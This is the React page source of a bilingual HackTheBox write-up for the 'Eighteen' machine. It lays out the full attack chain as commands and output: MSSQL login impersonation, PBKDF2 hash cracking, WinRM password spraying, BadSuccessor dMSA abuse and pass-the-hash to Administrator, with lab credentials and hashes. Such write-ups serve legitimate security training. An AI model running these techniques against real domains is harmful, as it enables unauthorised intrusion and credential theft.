import { Terminal, Key, Database, Shield, Users } from "lucide-react";
import { PageHeader } from "@/components/PageHeader";

import { T } from "@/components/T";
function CodeBlock({
  children,
  title,
  result,
}: {
  children: string;
  title?: React.ReactNode;
  result?: boolean;
}) {
  const label = result ? <T fr="Résultat" en="Output" /> : title;
  return (
    <div className="my-4">
      {label && (
        <p className={`mb-1 text-xs font-mono ${result ? "text-primary" : "text-muted-foreground"}`}>
          {label}
        </p>
      )}
      <pre className="overflow-x-auto rounded-lg border border-border bg-card p-4 font-mono text-sm text-muted-foreground">
        <code className="whitespace-pre">{children}</code>
      </pre>
    </div>
  );
}

export const metadata = {
  title: "Eighteen | Writeup HTB | 0xbbuddha",
  description: "Writeup de la machine Eighteen (HackTheBox, Easy, Windows) – MSSQL impersonation, hashcat, BadSuccessor dMSA.",
};

export default function WriteupEighteenPage() {
  return (
    <div className="mx-auto max-w-4xl px-4 py-8 sm:px-6 lg:px-10 lg:py-10">
      <PageHeader
        eyebrow="Writeup"
        title="Eighteen"
        description={<T fr="Creds MSSQL fournis. Impersonation de login pour extraire un hash depuis une DB interne, crack et spray WinRM, puis exploitation BadSuccessor (dMSA) pour hériter des credentials Administrator." en="MSSQL creds provided. Login impersonation to pull a hash out of an internal DB, crack it and spray it on WinRM, then BadSuccessor (dMSA) to inherit the Administrator credentials." />}
        breadcrumbs={[
          { label: "README", href: "/" },
          { label: "Writeups", href: "/writeups" },
          { label: "Eighteen" },
        ]}
        stats={[
          { label: <T fr="Plateforme" en="Platform" />, value: "HackTheBox" },
          { label: <T fr="Difficulté" en="Difficulty" />, value: "Easy" },
          { label: "Date", value: "2025-12-16" },
        ]}
        logo={{ src: "/htb-eighteen.png", alt: "Eighteen HTB machine avatar" }}
      />

      <article className="mt-8 space-y-10">

        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Terminal className="size-5 text-primary" />
            1. Reconnaissance
          </>} en={<><Terminal className="size-5 text-primary" /> 1. Reconnaissance</>} /></h2>
          <p className="text-muted-foreground"><T fr={<>
            Scan Nmap sur la machine <strong>DC01.eighteen.htb</strong> (10.10.11.95). Trois ports ouverts : HTTP (80, IIS), MSSQL 2022 (1433), WinRM (5985). Domaine AD : <strong>eighteen.htb</strong>.
          </>} en={<>Nmap scan of <strong>DC01.eighteen.htb</strong> (10.10.11.95). Three open ports: HTTP (80, IIS), MSSQL 2022 (1433), WinRM (5985). AD domain: <strong>eighteen.htb</strong>.</>} /></p>
          <CodeBlock title={<T fr="Commande" en="Command" />}>
{`nmap -Pn -sV -p- 10.10.11.95 -T5`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat" en="Output" />} result>
{`PORT     STATE SERVICE  VERSION
80/tcp   open  http     Microsoft IIS httpd 10.0
1433/tcp open  ms-sql-s Microsoft SQL Server 2022 16.00.1000.00; RTM
5985/tcp open  http     Microsoft HTTPAPI httpd 2.0`}
          </CodeBlock>
          <p className="text-muted-foreground"><T fr={<>
            Creds fournis en début de machine : <strong>kevin / iNa2we6haRj2gaw!</strong>
          </>} en={<>Creds given at the start of the machine: <strong>kevin / iNa2we6haRj2gaw!</strong></>} /></p>
        </section>

        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Database className="size-5 text-primary" />
            2. Accès MSSQL (kevin)
          </>} en={<><Database className="size-5 text-primary" /> 2. MSSQL access (kevin)</>} /></h2>
          <p className="text-muted-foreground"><T fr={<>
            Authentification locale sur MSSQL avec les creds fournis. Kevin est connecté en tant que <code className="rounded bg-muted px-1">guest</code> sur la DB, pas sysadmin, accès limité.
          </>} en={<>Local authentication on MSSQL with the provided creds. Kevin is logged in as <code className="rounded bg-muted px-1">guest</code> on the DB: not sysadmin, limited access.</>} /></p>
          <CodeBlock title={<T fr="Commande" en="Command" />}>
{`nxc mssql 10.10.11.95 -u kevin -p 'iNa2we6haRj2gaw!' --local-auth`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat" en="Output" />} result>
{`MSSQL  10.10.11.95  1433  DC01  [+] DC01\kevin:iNa2we6haRj2gaw!`}
          </CodeBlock>
          <p className="text-muted-foreground"><T fr={<>
            Énumération des logins SQL : kevin et <strong>appdev</strong> sont présents. Depuis <code className="rounded bg-muted px-1">mssqlclient.py</code>, vérification des permissions : kevin ne peut pas accéder à la base <strong>financial_planner</strong> directement.
          </>} en={<>Listing the SQL logins: kevin and <strong>appdev</strong> are there. From <code className="rounded bg-muted px-1">mssqlclient.py</code>, checking permissions: kevin can&apos;t reach the <strong>financial_planner</strong> database directly.</>} /></p>
          <CodeBlock title="Connexion directe">
{`mssqlclient.py 'eighteen.htb/kevin:iNa2we6haRj2gaw!@10.10.11.95'`}
          </CodeBlock>
          <CodeBlock title={<T fr="Vérification" en="Check" />}>
{`SQL (kevin  guest@master)> SELECT IS_SRVROLEMEMBER('sysadmin');
-- 0 → non sysadmin

SQL (kevin  guest@master)> USE financial_planner;
-- ERROR: The server principal "kevin" is not able to access the database`}
          </CodeBlock>
        </section>

        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Key className="size-5 text-primary" />
            3. Impersonation appdev → extraction du hash
          </>} en={<><Key className="size-5 text-primary" /> 3. Impersonating appdev → hash extraction</>} /></h2>
          <p className="text-muted-foreground"><T fr={<>
            Le login <strong>appdev</strong> a accès à <code className="rounded bg-muted px-1">financial_planner</code>. Kevin peut l&apos;impersoner via <code className="rounded bg-muted px-1">EXECUTE AS LOGIN</code>. La table <strong>users</strong> contient un hash Flask/PBKDF2 de l&apos;utilisateur admin.
          </>} en={<>The <strong>appdev</strong> login can access <code className="rounded bg-muted px-1">financial_planner</code>. Kevin can impersonate it with <code className="rounded bg-muted px-1">EXECUTE AS LOGIN</code>. The <strong>users</strong> table holds a Flask/PBKDF2 hash for the admin user.</>} /></p>
          <CodeBlock title={<T fr="Impersonation et lecture" en="Impersonation and read" />}>
{`SQL (kevin  guest@master)> EXECUTE AS LOGIN = 'appdev';
SQL (appdev  appdev@master)> USE financial_planner;
SQL (appdev  appdev@financial_planner)> SELECT * FROM users;`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat" en="Output" />} result>
{`id    username   email                password_hash                                               is_admin
----  ---------  -------------------  ----------------------------------------------------------  --------
1002  admin      admin@eighteen.htb   pbkdf2:sha256:600000$AMtzteQIG7yAbZIa$0673ad...887133       1`}
          </CodeBlock>
          <p className="text-muted-foreground"><T fr={<>
            Hash PBKDF2-SHA256 (600 000 rounds). Crackage avec hashcat mode <strong>10900</strong> sur rockyou.
          </>} en={<>PBKDF2-SHA256 hash (600,000 rounds). Cracked with hashcat mode <strong>10900</strong> against rockyou.</>} /></p>
          <CodeBlock title="Hashcat">
{`hashcat -m 10900 hash.txt ~/Downloads/rockyou.txt`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat" en="Output" />} result>
{`sha256:600000:QU10enRlUUlHN3lBYlpJYQ==:BnOt...Q=:iloveyou1`}
          </CodeBlock>
          <p className="text-muted-foreground"><T fr={<>
            Mot de passe crack : <strong>iloveyou1</strong>.
          </>} en={<>Cracked password: <strong>iloveyou1</strong>.</>} /></p>
        </section>

        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Users className="size-5 text-primary" />
            4. Spray WinRM → adam.scott
          </>} en={<><Users className="size-5 text-primary" /> 4. WinRM spray → adam.scott</>} /></h2>
          <p className="text-muted-foreground"><T fr={<>
            RID brute via MSSQL pour obtenir la liste des utilisateurs du domaine. Spray du mot de passe cracké sur WinRM.
          </>} en={<>RID brute force through MSSQL to get the list of domain users. Spraying the cracked password on WinRM.</>} /></p>
          <CodeBlock title={<T fr="Commande" en="Command" />}>
{`nxc mssql 10.10.11.95 -u kevin -p 'iNa2we6haRj2gaw!' --local-auth --rid-brute`}
          </CodeBlock>
          <CodeBlock title={<T fr="Utilisateurs identifiés (extrait)" en="Users found (excerpt)" />} result>
{`1606: EIGHTEEN\jamie.dunn
1607: EIGHTEEN\jane.smith
1608: EIGHTEEN\alice.jones
1609: EIGHTEEN\adam.scott
1610: EIGHTEEN\bob.brown
1611: EIGHTEEN\carol.white
1612: EIGHTEEN\dave.green`}
          </CodeBlock>
          <CodeBlock title="Spray WinRM">
{`nxc winrm 10.10.11.95 -u users.txt -p 'iloveyou1' --no-bruteforce`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat" en="Output" />} result>
{`WINRM  10.10.11.95  5985  DC01  [+] eighteen.htb\adam.scott:iloveyou1 (Pwn3d!)`}
          </CodeBlock>
          <CodeBlock title="Connexion WinRM">
{`evil-winrm-py -i 10.10.11.95 -u adam.scott -p 'iloveyou1'`}
          </CodeBlock>
        </section>

        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Shield className="size-5 text-primary" />
            5. Escalade de privilèges : BadSuccessor (dMSA)
          </>} en={<><Shield className="size-5 text-primary" /> 5. Privilege escalation: BadSuccessor (dMSA)</>} /></h2>
          <p className="text-muted-foreground"><T fr={<>
            Énumération des ACL sur les OUs avec <strong>PowerView</strong>. Le groupe <strong>IT</strong> (dont adam.scott est membre, RID 1604) possède <code className="rounded bg-muted px-1">CreateChild</code> sur <strong>OU=Staff</strong>.
          </>} en={<>Enumerating ACLs on the OUs with <strong>PowerView</strong>. The <strong>IT</strong> group (adam.scott is a member, RID 1604) has <code className="rounded bg-muted px-1">CreateChild</code> on <strong>OU=Staff</strong>.</>} /></p>
          <CodeBlock title={<T fr="Commande" en="Command" />}>
{`Import-Module .\PowerView.ps1
Get-DomainObjectAcl -Identity "OU=Staff,DC=eighteen,DC=htb" -ResolveGUIDS |
  ? { $_.SecurityIdentifier -match "1604" }`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat" en="Output" />} result>
{`ActiveDirectoryRights : CreateChild
SecurityIdentifier    : S-1-5-21-...-1604  (IT)`}
          </CodeBlock>
          <p className="text-muted-foreground"><T fr={<>
            <strong>BadSuccessor</strong> exploite <code className="rounded bg-muted px-1">CreateChild</code> sur une OU pour créer un compte dMSA (<em>Delegated Managed Service Account</em>) et lui faire hériter les credentials d&apos;un compte cible. On crée <strong>web_svc</strong> dans OU=Staff, lié à Administrator.
          </>} en={<><strong>BadSuccessor</strong> abuses <code className="rounded bg-muted px-1">CreateChild</code> on an OU to create a dMSA account (<em>Delegated Managed Service Account</em>) and make it inherit the credentials of a target account. We create <strong>web_svc</strong> in OU=Staff, linked to Administrator.</>} /></p>
          <CodeBlock title="Exploitation BadSuccessor">
{`.\BadSuccessor.exe escalate \
  -targetOU "OU=Staff,DC=eighteen,DC=htb" \
  -dmsa web_svc \
  -targetUser "CN=Administrator,CN=Users,DC=eighteen,DC=htb" \
  -dnshostname web_svc \
  -user adam.scott`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat" en="Output" />} result>
{`[+] Privileges Obtained.
[+] Created dMSA 'web_svc' in 'OU=Staff,DC=eighteen,DC=htb',
    linked to 'CN=Administrator,CN=Users,DC=eighteen,DC=htb'`}
          </CodeBlock>
        </section>

        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Key className="size-5 text-primary" />
            6. Récupération du hash Administrator
          </>} en={<><Key className="size-5 text-primary" /> 6. Getting the Administrator hash</>} /></h2>
          <p className="text-muted-foreground"><T fr={<>
            On obtient un TGT pour adam.scott, puis on demande un ST pour le dMSA <strong>web_svc$</strong> avec le flag <code className="rounded bg-muted px-1">-dmsa</code>. Même si la requête S4U2Proxy échoue, Kerberos expose dans sa réponse les <em>previous keys</em> du dMSA, ce sont les clés héritées d&apos;Administrator.
          </>} en={<>We get a TGT for adam.scott, then request an ST for the dMSA <strong>web_svc$</strong> with the <code className="rounded bg-muted px-1">-dmsa</code> flag. Even if the S4U2Proxy request fails, Kerberos returns the dMSA&apos;s <em>previous keys</em> in its reply, and those are the keys inherited from Administrator.</>} /></p>
          <CodeBlock title="TGT adam.scott">
{`getTGT.py eighteen.htb/adam.scott:'iloveyou1'`}
          </CodeBlock>
          <CodeBlock title={<T fr="ST pour web_svc$ (dMSA)" en="ST for web_svc$ (dMSA)" />}>
{`getST.py -k -no-pass -impersonate 'web_svc$' -dmsa -spn cifs/dc01.eighteen.htb eighteen.htb/adam.scott`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat (previous keys)" en="Output (previous keys)" />} result>
{`[*] Previous keys:
[*] EncryptionTypes.rc4_hmac: 0b133be956bfaddf9cea56701affddec  ← hash Administrator`}
          </CodeBlock>
          <p className="text-muted-foreground"><T fr={<>
            Le RC4 NTLM extrait est celui d&apos;<strong>Administrator</strong>. Pass-the-Hash via WinRM.
          </>} en={<>The extracted RC4 NTLM hash belongs to <strong>Administrator</strong>. Pass-the-Hash over WinRM.</>} /></p>
          <CodeBlock title="Pass-the-Hash Administrator">
{`evil-winrm-py -i dc01.eighteen.htb -u Administrator -H 0b133be956bfaddf9cea56701affddec`}
          </CodeBlock>
          <CodeBlock title="Flags">
{`type C:\\Users\\adam.scott\\Desktop\\user.txt
type C:\\Users\\Administrator\\Desktop\\root.txt`}
          </CodeBlock>
        </section>

        <section className="rounded-lg border border-border bg-card p-6">
          <h3 className="font-mono font-semibold text-primary"><T fr={<>Récap</>} en={<>Recap</>} /></h3>
          <ul className="mt-2 list-inside list-disc space-y-1 text-sm text-muted-foreground">
            <li><T fr={<>Recon : DC01 : IIS (80), MSSQL (1433), WinRM (5985), creds kevin fournis</>} en={<>Recon: DC01: IIS (80), MSSQL (1433), WinRM (5985), kevin creds provided</>} /></li>
            <li><T fr={<>MSSQL : EXECUTE AS appdev → financial_planner.users → hash PBKDF2 admin</>} en={<>MSSQL: EXECUTE AS appdev → financial_planner.users → admin PBKDF2 hash</>} /></li>
            <li><T fr={<>Hashcat -m 10900 → iloveyou1</>} en={<>Hashcat -m 10900 → iloveyou1</>} /></li>
            <li><T fr={<>RID brute → liste utilisateurs → spray WinRM → adam.scott (Pwn3d!)</>} en={<>RID brute → user list → WinRM spray → adam.scott (Pwn3d!)</>} /></li>
            <li><T fr={<>PowerView : IT group (RID 1604) a CreateChild sur OU=Staff</>} en={<>PowerView: IT group (RID 1604) has CreateChild on OU=Staff</>} /></li>
            <li><T fr={<>BadSuccessor : dMSA web_svc créé dans OU=Staff, lié à Administrator</>} en={<>BadSuccessor: dMSA web_svc created in OU=Staff, linked to Administrator</>} /></li>
            <li><T fr={<>getST.py -dmsa → previous keys → RC4 hash Administrator</>} en={<>getST.py -dmsa → previous keys → Administrator RC4 hash</>} /></li>
            <li><T fr={<>PTH evil-winrm → root</>} en={<>PTH evil-winrm → root</>} /></li>
          </ul>
        </section>

      </article>
    </div>
  );
}
